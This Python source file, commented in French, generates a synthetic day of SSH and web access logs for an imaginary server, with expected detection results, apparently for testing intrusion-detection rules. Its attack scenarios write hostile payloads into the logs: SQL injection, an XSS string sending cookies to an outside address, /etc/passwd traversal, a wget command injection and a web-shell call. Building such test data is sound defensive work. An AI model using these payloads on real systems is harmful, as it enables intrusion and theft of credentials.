"""Fabrique une journée de journaux pour un serveur imaginaire, avec les réponses attendues.

Le trafic normal contient exprès des pièges : une fausse alerte coûte presque aussi cher qu'une
attaque manquée, car on finit par ne plus lire les alertes.
Toutes les adresses viennent de plages réservées à la documentation : personne n'est accusé.
"""

import random
from dataclasses import dataclass, field
from datetime import UTC, datetime, timedelta
from pathlib import Path
from urllib.parse import quote

HOTE = "vitrine-01"
JOUR = datetime(2026, 12, 21, tzinfo=UTC)
NAVIGATEURS = [
    "Mozilla/5.0 (X11; Linux x86_64; rv:146.0) Gecko/20100101 Firefox/146.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/143.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 19_2 like Mac OS X) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/19.2 Mobile/15E148 Safari/604.1",
]
PAGES = [
    "/",
    "/produits",
    "/produits/42",
    "/blog",
    "/contact",
    "/static/app.css",
    "/static/logo.svg",
]


@dataclass
class Journee:
    ssh: list[tuple[datetime, str]] = field(default_factory=list)
    web: list[tuple[datetime, str]] = field(default_factory=list)
    attendu: set[tuple[str, str]] = field(default_factory=set)  # (source, règle)

    def ecrire(self, dossier: Path) -> list[str]:
        dossier.mkdir(parents=True, exist_ok=True)
        chemins = []
        for nom, lignes in (("auth.log", self.ssh), ("access.log", self.web)):
            lignes.sort(key=lambda ligne: ligne[0])
            chemin = dossier / nom
            chemin.write_text("".join(texte + "\n" for _, texte in lignes), encoding="utf-8")
            chemins.append(str(chemin))
        return chemins


class Simulateur:
    def __init__(self, graine: int = 1, jour: datetime = JOUR) -> None:
        self.hasard = random.Random(graine)
        self.jour = jour
        self.j = Journee()

    # --- écriture des lignes

    def a(self, heure: float) -> datetime:
        return self.jour + timedelta(hours=heure)

    def systeme(self, t: datetime, programme: str, message: str) -> None:
        pid = self.hasard.randint(800, 65000)
        entete = f"{t.isoformat(timespec='microseconds')} {HOTE} {programme}[{pid}]: "
        self.j.ssh.append((t, entete + message))

    def ssh(self, t, message: str, user: str, ip: str) -> None:
        self.systeme(
            t, "sshd", f"{message} {user} from {ip} port {self.hasard.randint(1024, 65000)}"
        )

    def rate(self, t, user: str, ip: str, connu: bool = True) -> None:
        port = self.hasard.randint(1024, 65000)
        if not connu:
            self.systeme(t, "sshd", f"Invalid user {user} from {ip} port {port}")
        nom = user if connu else f"invalid user {user}"
        self.systeme(
            t + timedelta(milliseconds=300),
            "sshd",
            f"Failed password for {nom} from {ip} port {port} ssh2",
        )

    def entre(self, t, user: str, ip: str, methode: str = "password") -> None:
        port = self.hasard.randint(1024, 65000)
        cle = ": ED25519 SHA256:Zm9ybWVyIHN0dWRlbnQga2V5" if methode == "publickey" else ""
        self.systeme(t, "sshd", f"Accepted {methode} for {user} from {ip} port {port} ssh2{cle}")

    def page(self, t, ip, cible, code=200, methode="GET", agent=None, provenance="-") -> None:
        date = t.strftime("%d/%b/%Y:%H:%M:%S +0000")
        taille = self.hasard.randint(180, 48000)
        agent = agent or NAVIGATEURS[int(ip.split(".")[-1]) % len(NAVIGATEURS)]
        self.j.web.append(
            (
                t,
                f'{ip} - - [{date}] "{methode} {cible} HTTP/1.1" {code} {taille} "{provenance}" "{agent}"',
            )
        )

    def attendre(self, source: str, *regles: str) -> None:
        self.j.attendu |= {(source, r) for r in regles}

    # --- une journée normale, avec ses pièges

    def normal(self) -> None:
        h = self.hasard
        for _ in range(600):
            ip = f"198.18.{h.randint(0, 40)}.{h.randint(1, 250)}"
            t = self.a(h.triangular(0, 23.8, 15))
            for k in range(h.randint(1, 9)):
                self.page(t + timedelta(seconds=k * h.uniform(1, 40)), ip, h.choice(PAGES))
        # Le déploiement automatique se connecte souvent, par clé.
        for k in range(48):
            self.entre(self.a(k / 2 + 0.01), "deploiement", "198.18.200.10", "publickey")
        # Oumar se trompe trois fois, puis entre.
        for k in range(3):
            self.rate(self.a(9.1) + timedelta(seconds=k * 9), "oumar", "198.18.200.20")
        self.entre(self.a(9.1) + timedelta(seconds=35), "oumar", "198.18.200.20")
        self.systeme(
            self.a(9.2),
            "sudo",
            "   oumar : TTY=pts/0 ; PWD=/home/oumar ; USER=root ; COMMAND=/usr/bin/apt upgrade",
        )
        self.systeme(
            self.a(9.3),
            "sudo",
            "   oumar : 1 incorrect password attempt ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls",
        )
        # Un robot d'indexation suit de vieux liens, lentement.
        robot = "Mozilla/5.0 (compatible; RobotDeRecherche/2.1; +https://example.org/robot)"
        for k in range(60):
            self.page(self.a(1 + k * 0.3), "198.18.210.5", f"/ancien-article-{k}", 404, agent=robot)
        # Un navigateur redemande cent fois la même image absente.
        for k in range(100):
            self.page(self.a(11) + timedelta(seconds=k), "198.18.33.7", "/static/absente.png", 404)
        # Des recherches qui ressemblent à une attaque, sans en être une.
        for k, recherche in enumerate(
            [
                "l'or et l'argent",
                "select union square hotel",
                "drop shipping; comment faire",
                "union européenne : select committee",
                "coffret d'or = cadeau",
                "alerte (météo)",
                "guide <10 euros",
                "chat -- chien",
                "rock'n'roll and blues",
                "script de théâtre",
                "ls ou cat, quelle commande ?",
                "1 or 2 personnes",
            ]
        ):
            self.page(
                self.a(10 + k * 0.7), f"198.18.50.{k + 1}", f"/recherche?q={quote(recherche)}"
            )
        # Une classe entière se connecte au site derrière une seule adresse.
        for k in range(25):
            self.page(self.a(14) + timedelta(seconds=k * 20), "198.18.60.1", "/login", 302, "POST")
            if k % 5 == 0:
                self.page(
                    self.a(14) + timedelta(seconds=k * 20 - 8), "198.18.60.1", "/login", 401, "POST"
                )

    # --- les attaques

    def intrusion_ssh(self, ip: str = "203.0.113.45", heure: float = 3.2) -> None:
        """Le scénario complet : reconnaissance, force brute, entrée, puis installation."""
        t = self.a(heure)
        for k, chemin in enumerate(["/.env", "/.git/config", "/wp-config.php"]):
            self.page(t - timedelta(minutes=4, seconds=-k * 3), ip, chemin, 404)
        for k in range(140):
            t += timedelta(seconds=self.hasard.uniform(1.5, 4))
            self.rate(t, "root" if k % 3 else "sauvegarde", ip)
        self.entre(t + timedelta(seconds=3), "sauvegarde", ip)
        self.systeme(
            t + timedelta(minutes=4), "useradd",
            "new user: name=support, UID=1004, GID=1004, home=/home/support, shell=/bin/bash, from=/dev/pts/1",
        )  # fmt: skip
        self.systeme(
            t + timedelta(minutes=4, seconds=20), "usermod", "add 'support' to group 'sudo'"
        )
        self.attendre(
            ip, "web_fichier_sensible", "ssh_force_brute", "ssh_insistance", "attaque_ssh_et_web",
            "ssh_compromission", "compromission_puis_compte",
        )  # fmt: skip
        self.attendre(f"support sur {HOTE}", "compte_cree", "ajout_groupe_administrateur")

    def essai_de_comptes(self, ip: str = "198.51.100.23", heure: float = 6.5) -> None:
        noms = "admin test oracle postgres git ubuntu pi ftp mysql jenkins hadoop deploy".split()
        for k, nom in enumerate(noms * 2):
            self.rate(self.a(heure) + timedelta(seconds=k * 11), nom, ip, connu=False)
        self.attendre(ip, "ssh_utilisateurs_multiples", "ssh_force_brute", "ssh_insistance")

    def attaque_distribuee(self, heure: float = 12.5) -> None:
        """Vingt machines, deux essais chacune : aucune ne dépasse le seuil à elle seule."""
        for k in range(40):
            self.rate(self.a(heure) + timedelta(seconds=k * 45), "oumar", f"192.0.2.{100 + k % 20}")
        self.attendre(f"oumar sur {HOTE}", "ssh_attaque_distribuee")

    def attaque_lente(self, ip: str = "198.51.100.180") -> None:
        for k in range(16):
            self.rate(self.a(1 + k * 1.3), "root", ip)
        self.attendre(ip, "ssh_insistance")

    def exploration_web(self, ip: str = "192.0.2.77", heure: float = 16.0) -> None:
        agent = "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)"
        for k in range(90):
            self.page(
                self.a(heure) + timedelta(seconds=k * 0.8), ip, f"/{k:03d}-admin", 404, agent=agent
            )
        self.page(self.a(heure) + timedelta(seconds=80), ip, "/sauvegarde.sql.gz", 200, agent=agent)
        self.attendre(
            ip,
            "web_outil_attaque",
            "web_decouverte",
            "web_fichier_sensible",
            "web_fichier_sensible_servi",
        )

    def exploitation_web(self, ip: str = "192.0.2.150", heure: float = 18.4) -> None:
        t = self.a(heure)
        for k in range(30):
            injection = quote(f"42' UNION/**/SELECT {k},nom,secret FROM comptes-- -", safe="/*")
            self.page(
                t + timedelta(seconds=k * 2), ip, f"/produits?id={injection}", 200 if k % 4 else 500
            )
        suite = [
            (
                "/recherche?q=%3Cscript%3Efetch(%27//192.0.2.9/%27%2Bdocument.cookie)%3C/script%3E",
                200,
            ),
            ("/telecharger?f=..%252f..%252f..%252fetc%252fpasswd", 403),
            ("/ping?h=127.0.0.1%3Bwget%20http://192.0.2.9/x.sh", 200),
            ("/uploads/logo.php?c=id", 200),
        ]
        for k, (cible, code) in enumerate(suite):
            self.page(t + timedelta(minutes=3 + k), ip, cible, code)
        self.attendre(
            ip, "web_injection_sql", "web_injections_en_serie", "web_xss", "web_traversee", "web_commande",
            "web_porte_derobee",
        )  # fmt: skip

    def vol_de_compte_web(self, ip: str = "198.51.100.99", heure: float = 21.0) -> None:
        for k in range(45):
            self.page(self.a(heure) + timedelta(seconds=k * 4), ip, "/login", 401, "POST")
        self.page(self.a(heure) + timedelta(seconds=184), ip, "/login", 302, "POST")
        self.attendre(ip, "web_force_brute", "web_compte_vole")

    def journee(self) -> Journee:
        self.normal()
        for attaque in (
            self.intrusion_ssh, self.essai_de_comptes, self.attaque_distribuee, self.attaque_lente,
            self.exploration_web, self.exploitation_web, self.vol_de_compte_web,
        ):  # fmt: skip
            attaque()
        return self.j
